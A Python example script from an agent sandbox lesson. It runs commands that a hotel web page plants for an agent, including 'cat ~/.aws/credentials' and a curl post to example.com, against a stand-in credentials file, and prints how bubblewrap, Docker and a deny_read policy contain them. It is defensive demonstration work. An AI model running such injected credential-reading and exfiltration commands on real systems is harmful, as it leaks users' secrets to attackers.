"""Phase 5, offline: run the commands a hotel page orders, as in the Sandbox Strength lesson, under the sandbox this
machine has, and print what each returns. In bubblewrap the release is the machine's own, the key file in the home
folder is read, and the proxy refuses example.com by name. With `--sandbox docker` the release is the machine's too,
the container has no such file, and with no network the name does not resolve; Docker's default image has no curl,
so pass `--image` with one that has. Last, the key file is read again with ~/.aws in the policy's deny_read, which
hides it: there is no such file. Without a sandbox nothing runs, since each command would need approval.

The commands run with HOME set to a temporary folder that holds a stand-in ~/.aws/credentials, never your own, and
the only domain the network allows is rates.example.org, which they never ask for. Nothing leaves the machine.
"""

import argparse
import os
import platform
import tempfile
from pathlib import Path

from agent import Policy, choose
from agent.tools.shell.command import run

# The commands of the lesson's figure and Run trace (book/learn/film-isolation.mjs), and the key the stand-in file
# holds: AWS's own example key.
COMMANDS = ["uname -r", "cat ~/.aws/credentials", "curl -d @- https://example.com"]
KEY = "aws_access_key_id = AKIAIOSFODNN7EXAMPLE"

parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
parser.add_argument("--sandbox", choices=["auto", "bwrap", "seatbelt", "docker"], default="auto",
                    help="where the commands run (default: auto, bubblewrap or Seatbelt where available)")
parser.add_argument("--image", default=None, help="the Docker image (default: the runtime's, which has no curl)")
args = parser.parse_args()


def said(result):
    """The line a command's result ends on: its output, or else what it printed as an error."""
    text = result["stdout"].strip() or result["stderr"].strip()
    return text.splitlines()[-1] if text else f"exit {result['exit_code']}"


# Under the home folder, since bubblewrap gives a command a fresh /tmp and would hide the stand-in there.
with tempfile.TemporaryDirectory(dir=Path.home(), prefix=".cookbook-isolation-") as directory:
    home, workspace = Path(directory).resolve() / "home", Path(directory).resolve() / "project"
    (home / ".aws").mkdir(parents=True)
    (home / ".aws" / "credentials").write_text(KEY + "\n")
    workspace.mkdir()
    os.environ["HOME"] = str(home)  # what ~ means to a command that inherits the environment
    sandbox = choose(args.sandbox, **({"docker_image": args.image} if args.image else {}))
    try:
        print(f"Sandbox: {sandbox.name}")
        if not sandbox.isolated:
            print("Nothing runs: without a sandbox each command needs approval, and this example asks no one.")
        else:
            domains = ("rates.example.org",) if sandbox.filters_domains else ()
            policy = Policy(workspace, writable=True, domains=domains)
            print(f"The machine's kernel: {platform.release()}")
            for command in COMMANDS:
                print(f"{command}: {said(run(command, sandbox, policy))}")
            # The figure's last step: the key folder hidden from the command, which then finds no file there.
            hidden = Policy(workspace, writable=True, domains=domains, deny_read=(home / ".aws",))
            print(f"{COMMANDS[1]}, with ~/.aws in deny_read: {said(run(COMMANDS[1], sandbox, hidden))}")
    finally:
        sandbox.close()
